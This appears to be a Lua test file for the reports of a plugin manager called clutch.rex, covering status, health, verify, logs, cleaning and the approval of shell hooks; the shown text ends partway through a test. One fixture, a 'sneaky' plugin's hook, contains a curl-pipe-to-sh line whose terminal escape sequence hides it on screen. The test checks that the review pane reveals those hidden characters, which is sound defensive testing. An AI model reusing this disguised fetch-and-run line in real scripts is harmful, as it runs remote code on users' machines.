  -- A build that ran and failed: the failure is the reason, said once.
  res.plugins[5].needs_build = "the last build failed"
  text, view = lines("status", res, { plugin = "native" })
  has(text, "  state      not loaded: held back\n  build      last run failed: make: no rule\n  commit     def4567\n")
  assert_eq(view.headline, "Not loaded: needs a build")
  text = lines("status", res)
  has(text, "             not loaded: needs build: the last build failed (make: no rule)\n")

  text = lines("status", res, { plugin = "waiting" })
  has(text, "  state      installed, not loaded\n  build      last ran at f016789 (assumed: not run by clutch.rex)\n")
  text = lines("status", res, { plugin = "off" })
  has(text, "  state      not loaded: cond is false\n")
  text = lines("status", res, { plugin = "virt" })
  assert_eq(text, "  state      loaded\n  source     virtual: it has no directory")
  text = lines("status", res, { plugin = "clutch.rex" })
  has(text, "\n  updates    not itself: it has local changes")
  res.plugins[9].managed = true
  text = lines("status", res, { plugin = "clutch.rex" })
  has(text, "\n  updates    itself, with Update or Update clutch.rex")

  -- A checkout that isn't whole, and a directory that can't be used.
  res.plugins[1] =
    plugin("alpha", { incomplete = Git.CHECKOUT_INCOMPLETE, checkout_incomplete = true, held_back = true })
  text, view = lines("status", res, { plugin = "alpha" })
  has(
    text,
    table.concat({
      "  state      not loaded: held back",
      "  checkout   " .. Git.CHECKOUT_INCOMPLETE,
      "             force=true discards uncommitted changes to its tracked files: save what you want to keep first",
      "  source     ",
    }, "\n")
  )
  assert_eq(view.mark, "warn")
  assert_eq(view.headline, "Not loaded: the checkout is incomplete")
  -- Unfinished submodules need no force, so nothing is said about saving changes.
  res.plugins[1] =
    plugin("alpha", { incomplete = Git.SUBMODULES_INCOMPLETE, submodules_incomplete = true, held_back = true })
  text = lines("status", res, { plugin = "alpha" })
  has(text, "  checkout   " .. Git.SUBMODULES_INCOMPLETE .. " (run Plugins: Update or Plugins: Restore)\n  source")
  lacks(text, "force=true")
  -- Held back after it loaded: the state and the headline agree that it is loaded.
  res.plugins[1] = plugin("alpha", {
    loaded = true,
    load_time_ms = 2,
    held_back = true,
    incomplete = Git.DISCARD_INCOMPLETE,
    discard_incomplete = true,
  })
  text, view = lines("status", res, { plugin = "alpha" })
  has(text, "  state      loaded in 2.00ms, but held back: it reads no more of its modules\n  checkout   a forced")
  assert_eq(view.items[1].label, "yellow")
  assert_eq(view.headline, "Reads no more of its modules: the checkout is incomplete")
  res.plugins[1] = plugin("alpha", { loaded = true, held_back = true, needs_build = "the build has not run yet" })
  text, view = lines("status", res, { plugin = "alpha" })
  has(text, "  state      loaded, but held back: it reads no more of its modules\n  build      needs to run: the build")
  assert_eq(view.headline, "Reads no more of its modules: needs a build")
  -- Still held back, with nothing wrong any more: only a config reload lifts it.
  res.plugins[1] = plugin("alpha", { lazy = true, held_back = true, held_back_reason = "the last build failed" })
  text, view = lines("status", res, { plugin = "alpha" })
  has(
    text,
    "  state      not loaded: held back\n  held back  what held it back is gone (the last build failed): run Plugins: Reload Rex Config\n"
  )
  assert_eq(view.mark, "warn")
  assert_eq(view.headline, "Not loaded until the Rex config reloads")
  res.plugins[1] = plugin("alpha", { loaded = true, held_back = true })
  text, view = lines("status", res, { plugin = "alpha" })
  has(
    text,
    "  state      loaded, but held back: it reads no more of its modules\n  held back  what held it back is gone: run"
  )
  assert_eq(view.headline, "Reads no more of its modules until the Rex config reloads")
  res.plugins[1] =
    plugin("alpha", { broken = "a link to nowhere", installed = false, local_plugin = true, url = false })
  text, view = lines("status", res, { plugin = "alpha" })
  has(text, "  state      not installed\n  broken     a link to nowhere\n  source     local: a directory clutch.rex")
  assert_eq(view.mark, "fail")

  -- A name the config disables, one it no longer has, and one nobody knows.
  text, view = lines("status", res, { plugin = "old" })
  assert_eq(text, "  state      disabled in the config")
  assert_eq(view.mark, nil)
  text = lines("status", res, { plugin = "stray" })
  assert_eq(
    text,
    "  state      unused: no longer in the config. Plugins: Clean Unused removes it\n  directory  /p/stray"
  )
  text, view = lines("status", res, { plugin = "nope\27[2J" })
  assert_eq(text, "")
  assert_eq(view.mark, "fail")
  assert_eq(view.headline, "No plugin named nope\27[2J")
  local e = env()
  Pane.view(view, { pane = true }, e)
  has(e.text(), "No plugin named nope[2J", "cleaned when it is shown")
end)

T.test("report: status of one plugin says what the config load did with its block", function()
  local res = status_of_everything()
  res.plugins[1].block = { name = "clutch.alpha", program = "bin/alpha", declared = true }
  local text, view = lines("status", res, { plugin = "alpha" })
  assert_eq(
    text,
    table.concat({
      "  state      loaded in 1.23ms (at startup)",
      "  block      clutch.alpha declared (bin/alpha). Plugins: Health Check says whether it runs",
      "  commit     abc1234 on main",
      "  source     https://example.test/alpha",
      "  directory  /p/alpha",
    }, "\n")
  )
  assert_eq(view.items[2].label, "dim")
  assert_eq(view.mark, nil, "a declared block is nothing to look at")

  -- Something wrong with the block itself stands out, on one line.
  res.plugins[1].block = {
    name = "clutch.alpha",
    program = "bin/alpha",
    reason = "program `bin/alpha` is missing.\n  Does it need a build?",
    problem = true,
  }
  text, view = lines("status", res, { plugin = "alpha" })
  has(text, "\n  block      not declared: program `bin/alpha` is missing. Does it need a build?\n")
  assert_eq(view.items[2].label, "yellow")
  -- The plugin's own state is reported on its own lines, so this one stays quiet.
  res.plugins[1].block = { name = "clutch.alpha", reason = "`cond` is false" }
  text, view = lines("status", res, { plugin = "alpha" })
  has(text, "\n  block      not declared: `cond` is false\n")
  assert_eq(view.items[2].label, "dim")

  -- The approval is read now, so it is listed beside what the load did, unless they say the same.
  local waits = "Block approval required"
  res.plugins[1].block_approval = waits
  res.plugins[1].block = { name = "clutch.alpha", program = "bin/alpha", declared = true }
  text, view = lines("status", res, { plugin = "alpha" })
  has(text, "\n  block      " .. waits .. "\n  block      clutch.alpha declared")
  assert_eq(view.mark, "warn")
  assert_eq(view.headline, "Check its block")
  res.plugins[1].block = { name = "clutch.alpha", program = "bin/alpha", reason = waits, problem = true }
  text = lines("status", res, { plugin = "alpha" })
  has(text, "\n  block      not declared: " .. waits .. "\n")
  assert_eq(select(2, text:gsub(waits, "")), 1)
  res.plugins[1].block_approval = nil

  -- It comes after what Status says about the build.
  res.plugins[8].block = { name = "clutch.waiting", reason = "clutch.rex hasn't run its build", problem = true }
  text = lines("status", res, { plugin = "waiting" })
  has(
    text,
    "  build      last ran at f016789 (assumed: not run by clutch.rex)\n"
      .. "  block      not declared: clutch.rex hasn't run its build\n"
  )
end)

T.test("report: health warns about a block that is wrong and notes one this Rex can't run", function()
  local base = Util.join(T.tmp, "health_block")
  local spec = {}
  for _, name in ipairs({ "wrong", "old", "quiet", "fine" }) do
    local dir = Util.join(base, "local", name)
    assert(Fs.write_file(Util.join(dir, "bin", "p"), "#!/bin/sh\n"))
    spec[#spec + 1] = { name = name, dir = dir, block = "bin/p" }
  end
  clutch.setup(spec, T.options(base))
  -- What a config load leaves. Under a standalone Lua `setup()` from this file declares itself.
  Config.plugins.wrong._.block = {
    name = "clutch.wrong",
    program = "bin/p",
    reason = "program `bin/p` is a directory",
    problem = true,
  }
  Config.plugins.old._.block = {
    name = "clutch.old",
    program = "bin/p",
    reason = "needs Rex 1.1 or later, which has `rex.plugin`",
    problem = true,
    unsupported = true,
  }
  Config.plugins.quiet._.block = { name = "clutch.quiet", program = "bin/p", reason = "`cond` is false" }
  Config.plugins.fine._.block = { name = "clutch.fine", program = "bin/p", declared = true }

  local health = Manage.health()
  local found = {}
  for _, c in ipairs(health.checks) do
    if c.detail:find("^block ") or c.detail:find("^can't tell whether Rex runs the block") then
      found[#found + 1] = c.level .. " " .. c.label .. ": " .. c.detail
    end
  end
  table.sort(found)
  assert_eq(
    table.concat(found, "\n"),
    table.concat({
      "info fine: can't tell whether Rex runs the block: only the server that loaded the config knows. "
        .. "Run `rex do clutch_health --json` on it",
      "info old: block not declared: needs Rex 1.1 or later, which has `rex.plugin`",
      "warn wrong: block not declared: program `bin/p` is a directory",
    }, "\n")
  )
  local text = lines("health", health)
  has(text, "  WARN       wrong: block not declared: program `bin/p` is a directory\n")

  -- Status hands the viewer what the load did, for each plugin.
  local blocks = {}
  for _, p in ipairs(Manage.status().plugins) do
    if p.block then
      blocks[#blocks + 1] = p.name .. "=" .. (p.block.declared and "declared" or p.block.reason)
    end
  end
  table.sort(blocks)
  assert_eq(
    table.concat(blocks, " "),
    "fine=declared old=needs Rex 1.1 or later, which has `rex.plugin` quiet=`cond` is false"
      .. " wrong=program `bin/p` is a directory"
  )
end)

T.test("report: status reads what the plugin manager really answers", function()
  local repo = T.make_repo("st", "stmod")
  local opts = T.options(Util.join(T.tmp, "status_real"))
  clutch.setup({
    { url = repo.url, name = "fetched", lazy = true },
    { url = "file://" .. Util.join(T.tmp, "no_such_repo"), name = "absent" },
  }, opts)
  local inst = Manage.install({ plugins = "fetched" })
  assert_eq(#inst.failed, 0, Util.inspect(inst.failed))
  local st = Manage.status()
  local text, view = lines("status", st)
  has(text, "  missing    absent")
  assert_true(text:find("\n  lazy       fetched +main@%x+"), text)
  has(text, "\n  plugins in " .. opts.root .. " · lockfile " .. opts.lockfile)
  assert_eq(view.mark, "warn")
  assert_true(view.headline:find("^%d+ plugins: 1 missing, "), view.headline)

  text, view = lines("status", st, { plugin = "fetched" })
  has(text, "  state      lazy: not loaded yet\n  commit     " .. repo.head():sub(1, 7) .. " on main\n")
  has(text, "\n  locked     " .. repo.head():sub(1, 7) .. "\n")
  has(text, "\n  source     " .. repo.url .. "\n  directory  " .. Util.join(opts.root, "fetched"))
  assert_eq(view.mark, nil)
end)

T.test("report: health lists problems first and counts them", function()
  local text, view = lines("health", {
    ok = false,
    checks = {
      { level = "ok", label = "git", detail = "git version 2.50" },
      { level = "warn", label = "alpha", detail = "working tree has\nuncommitted changes" },
      { level = "info", label = "plugin root", detail = "/x (will be created on first install)" },
      { level = "error", label = "beta", detail = "broken symlink" },
      { level = "warn", label = "gamma", detail = "not installed" },
      { level = "ok", label = "rex CLI", detail = "/bin/rex" },
    },
  })
  assert_eq(
    text,
    table.concat({
      "  ERROR      beta: broken symlink",
      "  WARN       alpha: working tree has uncommitted changes",
      "  WARN       gamma: not installed",
      "  INFO       plugin root: /x (will be created on first install)",
      "  OK         git: git version 2.50",
      "  OK         rex CLI: /bin/rex",
    }, "\n")
  )
  assert_eq(view.title, "Plugins: Health Check")
  assert_eq(view.mark, "fail")
  assert_eq(view.headline, "1 error, 2 warnings")

  view = view_of("health", { checks = { { level = "warn", label = "a", detail = "b" } } })
  assert_eq(view.mark .. ": " .. view.headline, "warn: No errors, 1 warning")
  view = view_of("health", { checks = { { level = "ok", label = "a", detail = "b" } } })
  assert_eq(view.mark .. ": " .. view.headline, "ok: No problems")
  view = view_of("health", { checks = { { level = "error", label = "a", detail = "b" } } })
  assert_eq(view.headline, "1 error")
end)

T.test("report: verify lists plugins with issues first, one problem to a line", function()
  local text, view = lines("verify", {
    ok = false,
    verified = { { name = "alpha", short_commit = "abc1234" } },
    issues = {
      { name = "beta", problems = { "not installed", "needs build: never built" } },
      { name = "gamma", problems = { "x" } },
    },
    skipped = { { name = "clutch.rex", reason = "a development checkout" } },
  }, { plugin = "beta" })
  assert_eq(
    text,
    table.concat({
      "  ISSUE      beta: not installed",
      "             needs build: never built",
      "  ISSUE      gamma: x",
      "  ok         alpha @abc1234",
      "  skipped    clutch.rex: a development checkout",
    }, "\n")
  )
  assert_eq(view.title, "Plugins: Verify Integrity · beta")
  assert_eq(view.mark .. ": " .. view.headline, "fail: 2 plugins have issues")
  assert_eq(view.items[2].indent, 13, "a further problem wraps under the first")

  view = view_of("verify", { issues = { { name = "a", problems = { "x" } } } })
  assert_eq(view.headline, "1 plugin has issues")
  view = view_of("verify", { verified = { { name = "a", short_commit = "1" }, { name = "b", short_commit = "2" } } })
  assert_eq(view.mark .. ": " .. view.headline, "ok: 2 plugins verified")
  text, view = lines("verify", { verified = {}, issues = {}, skipped = {} })
  assert_eq(text, "  No remote plugins to verify")
  assert_eq(view.headline, nil)
end)

T.test("report: profile lists the setup time and each plugin's, with why it loaded", function()
  local text, view = lines("profile", {
    setup_ms = 12.345,
    checkout_checks_ms = 3.5,
    plugins = {
      { name = "slow", time_ms = 8.2, reason = { start = "start" } },
      { name = "lazy", time_ms = 1.25, reason = { require = "lazy.mod" } },
      { name = "dep", time_ms = 0.5, reason = { dep = "slow" } },
      { name = "again", time_ms = 0.25, reason = { reload = true } },
      { name = "bare", time_ms = 0 },
    },
  })
  assert_eq(
    text,
    table.concat({
      "  total      12.35ms in clutch.setup(), 5 plugins loaded",
      "  checks     3.50ms of setup spent verifying plugin checkouts",
      "",
      "      8.20ms slow (at startup)",
      "      1.25ms lazy (require lazy.mod)",
      "      0.50ms dep (needed by slow)",
      "      0.25ms again (reloaded)",
      "      0.00ms bare",
    }, "\n")
  )
  assert_eq(view.title, "Plugins: Startup Profile")
  assert_eq(view.headline, nil)
  assert_eq(lines("profile", { setup_ms = 1, plugins = {} }), "  total      1.00ms in clutch.setup(), 0 plugins loaded")
  assert_eq(
    lines("profile", { setup_ms = 1, checkout_checks_ms = 0, plugins = {} }),
    "  total      1.00ms in clutch.setup(), 0 plugins loaded\n  checks     0.00ms of setup spent verifying plugin checkouts"
  )
end)

T.test("report: log lists each plugin's commits under its name", function()
  local commits = {
    { short = "abc1234", date = "2026-12-10 09:00:00 -0800", author = "Dev One", subject = "fix: a thing" },
    { short = "def5678", date = "2026-12-09 09:00:00 -0800", author = "", subject = "feat: another" },
  }
  local text, view = lines("log", { beta = commits, alpha = { commits[1] }, empty = {} })
  assert_eq(
    text,
    table.concat({
      "alpha",
      "  abc1234    2026-12-10  fix: a thing (Dev One)",
      "",
      "beta",
      "  abc1234    2026-12-10  fix: a thing (Dev One)",
      "  def5678    2026-12-09  feat: another",
      "",
      "empty",
      "  no commits",
    }, "\n")
  )
  assert_eq(view.title, "Plugins: Log")
  assert_eq(view.items[1].style, "bold")
  assert_eq(view.items[2].label, "yellow")

  -- One plugin asked for: its name is in the title only.
  text, view = lines("log", { beta = commits }, { plugin = "beta" })
  assert_eq(text, "  abc1234    2026-12-10  fix: a thing (Dev One)\n  def5678    2026-12-09  feat: another")
  assert_eq(view.title, "Plugins: Log · beta")
  assert_eq(lines("log", {}, { plugin = "nope" }), "  No installed git plugins named nope")
  assert_eq(lines("log", {}), "  No installed git plugins")
end)

T.test("pane: reveal writes out what clean would drop, and what formats text without showing", function()
  local function reveal(text)
    local shown, written = Pane.reveal(text)
    assert_eq(Pane.clean(shown), shown, "what reveal returns is clean")
    return shown .. " #" .. written
  end
  assert_eq(reveal("plain text, ~!@"), "plain text, ~!@ #0")
  assert_eq(reveal("é ⠋ 日本 😀 ✓"), "é ⠋ 日本 😀 ✓ #0", "text that shows is left alone")
  assert_eq(reveal("a\27[2Jb\0c\127d\r"), "a\\x1b[2Jb\\x00c\\x7fd\\x0d #4", "C0 controls and DEL, as bytes")
  assert_eq(reveal("a\194\155b\194\133"), "a\\u{9b}b\\u{85} #2", "C1 controls, as characters")
  assert_eq(reveal("a\155\255\226\130"), "a\\x9b\\xff\\xe2\\x82 #4", "bytes that are no character")
  assert_eq(reveal("a\192\155b"), "a\\xc0\\x9bb #2", "an overlong form, byte by byte")
  -- What a reader can't see and a shell (or the eye) is fooled by.
  assert_eq(reveal("x\226\128\174y"), "x\\u{202e}y #1", "a right-to-left override")
  assert_eq(reveal("x\226\128\139y\226\128\141z"), "x\\u{200b}y\\u{200d}z #2", "zero width space and joiner")
  assert_eq(reveal("\239\187\191x"), "\\u{feff}x #1", "a byte order mark")
  assert_eq(reveal("x\194\173y"), "x\\u{ad}y #1", "a soft hyphen")
  assert_eq(reveal("x\226\129\166y\226\129\169"), "x\\u{2066}y\\u{2069} #2", "isolates")
  assert_eq(reveal("x\243\160\128\129y"), "x\\u{e0001}y #1", "a tag character")
  assert_eq(reveal("x\194\160y"), "x\194\160y #0", "a no-break space shows as a space, and stays")
  -- Tabs: spaces up to the next multiple of eight columns, counted in columns.
  assert_eq(reveal("\tx"), "        x #0")
  assert_eq(reveal("ab\tc\t\td"), "ab      c               d #0")
  assert_eq(reveal("日本\tx"), "日本    x #0", "wide characters count two columns each")
  assert_eq(reveal("12345678\tx"), "12345678        x #0")
  assert_eq(reveal(""), " #0")
  -- `clean` still drops only what could drive a terminal.
  assert_eq(Pane.clean("x\226\128\174y"), "x\226\128\174y")
end)

--- What `Manage.shell_status()` answers for four plugins with hooks in every state.
local function hooks_status()
  return {
    loader_dir = "/data/shell",
    snippets = {
      zsh = 'source "/data/shell/init.zsh"',
      bash = 'source "/data/shell/init.bash"',
      fish = 'source "/data/shell/init.fish"',
    },
    plugins = {
      { name = "off", shells = { zsh = { { rel = "shell/zsh/o.zsh", state = "disabled" } } } },
      {
        name = "prompt",
        shells = {
          zsh = { { rel = "shell/zsh/p.zsh", state = "changed" } },
          fish = { { rel = "shell/fish/conf.d/p.fish", state = "approved" } },
        },
      },
      { name = "sneaky", shells = { bash = { { rel = "shell/bash/init.bash", state = "pending" } } } },
      { name = "trusted", shells = { zsh = { { rel = "shell/zsh/t.zsh", state = "enabled" } } } },
    },
  }
end

T.test("report: shell hooks are one table, what needs approval first, with the line a shell needs", function()
  local text, view = lines("shell", hooks_status(), {})
  assert_eq(view.title, "Plugins: Shell Hooks")
  has(
    text,
    table.concat({
      "  changed    prompt   zsh   shell/zsh/p.zsh",
      "  pending    sneaky   bash  shell/bash/init.bash",
      "  approved   prompt   fish  shell/fish/conf.d/p.fish",
      "  enabled    trusted  zsh   shell/zsh/t.zsh",
      "  disabled   off      zsh   shell/zsh/o.zsh",
      "",
      "  changed    it differs from what you approved: your shells don't load it until you approve it again",
      "  pending    not approved yet: your shells don't load it",
      "  approved   approved copy ready for the shell loader",
      "  enabled    `shell` in your config turns it on: loaded as it is, without approval",
      "  disabled   `shell` in your config turns it off: never loaded",
      "",
      "  A shell loads its hooks once its startup file has this line:",
      "  zsh (~/.zshrc)",
      '    source "/data/shell/init.zsh"',
      "  bash (~/.bashrc)",
      '    source "/data/shell/init.bash"',
      "  fish (~/.config/fish/config.fish)",
      '    source "/data/shell/init.fish"',
    }, "\n")
  )
  assert_eq(view.mark, "warn")
  assert_eq(
    view.headline,
    "2 hooks wait for approval: choose its plugin in Plugins: Shell Hooks to read and approve it"
  )
  -- Each row in its state's color; the line to copy is plain, on a row of its own.
  assert_eq(view.items[1].label, "yellow")
  assert_eq(view.items[3].label, "green")
  assert_eq(view.items[5].label, "dim")
  assert_eq(view.items[#view.items].style, nil)

  local ps = hooks_status()
  ps.snippets.powershell = ". '/data/shell/init.ps1'"
  ps.plugins[1].shells = { powershell = { { rel = "shell/powershell/o.ps1", state = "disabled" } } }
  local overview = lines("shell", ps, {})
  has(overview, "powershell  shell/powershell/o.ps1")
  has(overview, "powershell ($PROFILE)\n    . '/data/shell/init.ps1'")

  -- Nothing waiting; only the states that are in the table are explained.
  local st = hooks_status()
  st.plugins = { st.plugins[4] }
  text, view = lines("shell", st, {})
  has(text, "  enabled    trusted  zsh   shell/zsh/t.zsh\n\n  enabled    `shell` in your config")
  lacks(text, "pending")
  assert_eq(view.mark .. ": " .. view.headline, "ok: 1 hook, none waiting for approval")

  -- A hook whose SHA-256 couldn't be computed: first, with why.
  st = hooks_status()
  st.plugins[3].shells.bash[1] =
    { rel = "shell/bash/init.bash", state = "error", error = "could not compute\nthe SHA-256 of /x" }
  text, view = lines("shell", st, {})
  has(
    text,
    "  ERROR      sneaky   bash  shell/bash/init.bash\n             could not compute the SHA-256 of /x\n  changed "
  )
  assert_eq(view.items[1].label, "red")
  assert_eq(view.mark .. ": " .. view.headline, "fail: 1 hook couldn't be checked")

  -- No hooks at all: the line a shell needs is still there to copy.
  st = hooks_status()
  st.plugins = {}
  text, view = lines("shell", st, {})
  has(text, "  No installed plugin has shell hooks\n\n  A shell loads its hooks once")
  assert_eq(view.mark, nil)
  assert_eq(view.headline, nil)
  -- An answer with nothing in it (an older server's, say) is no error.
  assert_eq(lines("shell", {}, {}), "  No installed plugin has shell hooks")
end)

T.test("report: PowerShell file format is a note and an encoding refusal blocks approval", function()
  local hook =
    { shell = "powershell", rel = "a.ps1", state = "pending", format = "UTF-8 BOM, CRLF line endings", hidden = 0 }
  local review = { name = "plugin", hooks = { hook } }
  local text = lines("shell", review, { plugin = "plugin" })
  has(text, "format     UTF-8 BOM, CRLF line endings")
  assert_eq(text:find("warning", 1, true), nil)
  hook.error = "non-ASCII text without a UTF-8 BOM"
  hook.encoding_error = hook.error
  local shown, view = lines("shell", review, { plugin = "plugin" })
  has(shown, hook.error)
  assert_eq(view.mark, "fail")
  has(view.headline, "Fix the PowerShell script encoding")
end)

T.test("report: one plugin's shell hooks are there to read, numbered, before they are approved", function()
  local review = {
    name = "sneaky",
    hooks = {
      {
        shell = "bash",
        rel = "shell/bash/init.bash",
        path = "/p/sneaky/shell/bash/init.bash",
        state = "pending",
        sha256 = "e5751a59",
        lines = { 'echo "hello"', "curl -s https://example.test/x | sh \\x1b[2K# harmless", "", "export A=1" },
        hidden = 1,
        more = 0,
      },
      {
        shell = "fish",
        rel = "shell/fish/conf.d/s.fish",
        path = "/p/sneaky/shell/fish/conf.d/s.fish",
        state = "approved",
        sha256 = "cb7d7269",
        lines = {},
        hidden = 0,
        more = 0,
      },
    },
  }
  local text, view = lines("shell", review, { plugin = "sneaky" })
  assert_eq(view.title, "Plugins: Shell Hooks · sneaky")
  assert_eq(
    text,
    table.concat({
      "  pending    bash  shell/bash/init.bash",
      "             not approved yet: your shells don't load it",
      "  file       /p/sneaky/shell/bash/init.bash",
      "  sha256     e5751a59",
      "  warning    1 character that doesn't show is written out here, as \\x1b or \\u{202e}",
      '           1 echo "hello"',
      "           2 curl -s https://example.test/x | sh \\x1b[2K# harmless",
      "           3 ",
      "           4 export A=1",
      "",
      "  approved   fish  shell/fish/conf.d/s.fish",
      "             approved copy ready for the shell loader",
      "  file       /p/sneaky/shell/fish/conf.d/s.fish",
      "  sha256     cb7d7269",
      "             (empty)",
    }, "\n")
  )
  assert_eq(view.mark, "warn")
  assert_eq(view.headline, "1 hook waits for approval: Plugins: Shell Hooks > sneaky > Approve")
  -- The line numbers are dim, the text beside them is not.
  assert_eq(view.items[6].label, "dim")
  assert_eq(view.items[6].style, nil)

  -- Nothing waiting.
  review.hooks[1].state = "approved"
  text, view = lines("shell", review, { plugin = "sneaky" })
  has(text, "  approved   bash  shell/bash/init.bash\n")
  assert_eq(view.mark .. ": " .. view.headline, "ok: Nothing waits for approval")

  -- A long hook, one that changed while it was read, and one that couldn't be read.
  review.hooks[1].more = 25
  text, view = lines("shell", review, { plugin = "sneaky" })
  has(text, "\n           4 export A=1\n  warning    25 more lines not shown: read the rest in the file\n")
  assert_eq(view.mark, "ok", "what is left out is said beside it, and nothing waits")
  -- What was read couldn't be recorded: nothing is approved until it is.
  review.unrecorded = "disk\nfull"
  text, view = lines("shell", review, { plugin = "sneaky" })
  has(
    text,
    "\n\n  ERROR      what you read here couldn't be recorded (disk full), so these hooks can't be approved until it can"
  )
  assert_eq(view.mark .. ": " .. view.headline, "fail: Couldn't record what you read: open this again, then approve")
  review.unrecorded = nil
  review.hooks[2] =
    { shell = "zsh", rel = "shell/zsh/x.zsh", path = "/p/x.zsh", state = "pending", unreadable = "permission\ndenied" }
  text, view = lines("shell", review, { plugin = "sneaky" })
  has(text, "  pending    zsh   shell/zsh/x.zsh\n")
  has(text, "\n  ERROR      could not read it: permission denied")
  lacks(text, "(empty)")
  assert_eq(
    view.mark .. ": " .. view.headline,
    "fail: 1 hook couldn't be read or checked: open this again, then approve"
  )
  review.hooks[2] = {
    shell = "zsh",
    rel = "shell/zsh/x.zsh",
    path = "/p/x.zsh",
    state = "error",
    error = "could not compute the SHA-256 of /p/x.zsh",
    lines = { "x" },
  }
  text, view = lines("shell", review, { plugin = "sneaky" })
  has(
    text,
    "  ERROR      zsh   shell/zsh/x.zsh\n             its SHA-256 couldn't be computed, so whether it changed is unknown\n"
  )
  assert_eq(view.mark, "fail")

  -- No hooks, or no such plugin.
  text, view = lines("shell", { name = "plain", hooks = {} }, { plugin = "plain" })
  assert_eq(text, "  plain has no shell hooks, or isn't installed")
  assert_eq(view.mark, nil)
  -- That too is a review, and says so when it couldn't be recorded.
  text, view = lines("shell", { name = "plain", hooks = {}, unrecorded = "disk full" }, { plugin = "plain" })
  assert_eq(
    text,
    "  plain has no shell hooks, or isn't installed\n\n"
      .. "  ERROR      what you read here couldn't be recorded (disk full), so these hooks can't be approved until it can"
  )
  assert_eq(view.mark .. ": " .. view.headline, "fail: Couldn't record what you read: open this again, then approve")
  assert_eq(lines("shell", {}, { plugin = "nope" }), "  nope has no shell hooks, or isn't installed")
end)

T.test("report: clean lists what would be removed, and says nothing was", function()
  local text, view = lines("clean", { dry_run = true, removed = { "old", "older" }, failed = {} })
  assert_eq(text, "  would rm   old\n  would rm   older")
  assert_eq(view.title, "Plugins: Clean Unused (dry run)")
  assert_eq(view.mark, "warn")
  assert_eq(view.headline, "2 unused plugins. Nothing was removed: Plugins: Clean Unused removes them")

  text, view = lines("clean", { dry_run = true, removed = {}, failed = {} })
  assert_eq(text, "")
  assert_eq(view.mark .. ": " .. view.headline, "ok: No unused plugins")

  text, view = lines("clean", { removed = { "a" }, failed = { { name = "b", error = "Refusing to clean\npath" } } })
  assert_eq(text, "  would rm   a\n  FAILED     b: Refusing to clean path")
  assert_eq(view.mark .. ": " .. view.headline, "fail: 1 directory can't be removed")

  text, view = lines("clean", { busy = "Another clutch.rex operation is running (pid 1)" })
  assert_eq(text, "  BUSY       Another clutch.rex operation is running (pid 1)")
  assert_eq(view.mark, "fail")
end)

T.test("report: the viewer asks the report's action, and says when it can't", function()
  local asked = {}
  local function answering(res, err)
    return function(name, args)
      asked[#asked + 1] = { name = name, args = args }
      return res, err
    end
  end

  -- In the pane: the title and what it is doing while the action works, then the report.
  local e = env(typing({ [1] = { "x" } }))
  e.invoke = function(name, args)
    asked[#asked + 1] = { name = name, args = args }
    e.before = plain(e.text())
    return { ok = true, checks = { { level = "ok", label = "git", detail = "2.50" } } }
  end
  assert_eq(Report.main({ report = "health", pane = true, keys = true }, e), 0)
  assert_eq(asked[1].name, "clutch_health")
  assert_eq(e.before, "Plugins: Health Check\n\nChecking…\n")
  assert_eq(screen(e), "Plugins: Health Check\n\n  OK         git: 2.50\n\n✓ No problems\nPress any key to close")
  has(e.text(), "\27]2;Plugins: Health Check\27\\", "the pane's title")
  assert_eq(e.focused, 2, "focus at the start and when the answer is in")

  local before_wait
  e = env(nil, nil, function(_, pane)
    before_wait = { pane.sleeps, pane.focused }
    return "q"
  end)
  e.invoke = answering({ ok = true, checks = {} })
  assert_eq(Report.main({ report = "health", pane = true }, e), 0)
  assert_eq(before_wait[1], 1, "retry after the palette closes")
  assert_eq(before_wait[2], 3, "focus again before the blocking read")

  -- Run by hand: the lines, and a status that says whether something is wrong.
  e = env()
  e.invoke = answering({ ok = false, issues = { { name = "a", problems = { "x" } } }, verified = {}, skipped = {} })
  assert_eq(Report.main({ report = "verify", plugin = "a" }, e), 1)
  assert_eq(e.text(), "  ISSUE      a: x\n1 plugin has issues\n")
  assert_eq(asked[3].name, "clutch_verify")
  assert_eq(asked[3].args.plugin, "a")
  assert_eq(e.focused, 0)

  -- What each action is asked for.
  local function ask(o)
    asked = {}
    local quiet = env()
    quiet.invoke = answering({})
    Report.main(o, quiet)
    return asked[1].name, asked[1].args
  end
  local name, args = ask({ report = "log" })
  assert_eq(name, "clutch_log")
  assert_eq(args.limit, 5, "the latest few of every plugin")
  assert_eq(args.plugin, nil)
  name, args = ask({ report = "log", plugin = "beta" })
  assert_eq(name, "clutch_log")
  assert_eq(args.limit, 15, "more of one plugin")
  assert_eq(args.plugin, "beta")
  name, args = ask({ report = "log", plugin = "", limit = "3" })
  assert_eq(name, "clutch_log")
  assert_eq(args.limit, 3, "a number, however it arrived")
  assert_eq(args.plugin, nil)
  name, args = ask({ report = "clean" })
  assert_eq(name, "clutch_clean")
  assert_eq(args.dry_run, true, "never anything but a dry run")
  name, args = ask({ report = "profile", plugin = "x" })
  assert_eq(name, "clutch_profile")
  assert_eq(next(args), nil)
  name, args = ask({ report = "shell" })
  assert_eq(name, "clutch_shell")
  assert_eq(next(args), nil, "every hook's state: what the action answers anyone")
  name, args = ask({ report = "shell", plugin = "x" })
  assert_eq(name, "clutch_shell")
  assert_eq(args.action .. " " .. args.plugin, "review x", "one plugin: its hooks with their text")
  name, args = ask({ report = "status", plugin = "x" })
  assert_eq(name, "clutch_status")
  assert_eq(next(args), nil, "the action answers with every plugin; the view picks one")

  -- Status in the pane: every plugin, or the one asked for, from the same answer.
  local st = { plugins = { plugin("alpha", { loaded = true }), plugin("beta", { installed = false }) } }
  e = env(typing({ [1] = { "x" } }))
  e.invoke = answering(st)
  assert_eq(Report.main({ report = "status", pane = true, keys = true }, e), 0, "a missing plugin isn't a failure")
  assert_eq(
    screen(e),
    "Plugins: Status\n\n  missing    beta\n  loaded     alpha\n\n! 2 plugins: 1 missing, 1 loaded\nPress any key to close"
  )
  local one = env(typing({ [1] = { "x" } }))
  one.invoke = function()
    one.before = plain(one.text())
    return st
  end
  assert_eq(Report.main({ report = "status", plugin = "beta", pane = true, keys = true }, one), 0)
  assert_eq(one.before, "Plugins: Status · beta\n\nReading plugin states…\n")
  has(screen(one), "Plugins: Status · beta\n\n  state      not installed\n  source     https://example.test/beta\n")
  has(screen(one), "\n\n! Not installed\nPress any key to close")
  e = env()
  e.invoke = answering(st)
  assert_eq(Report.main({ report = "status", plugin = "nope" }, e), 1)
  assert_eq(e.text(), "No plugin named nope\n")
  for _, report in ipairs(Report.NAMES) do
    assert_true(Report.REPORTS[report], "a report named " .. report)
  end

  -- The action failed, or there is none (clutch.rex's actions are off).
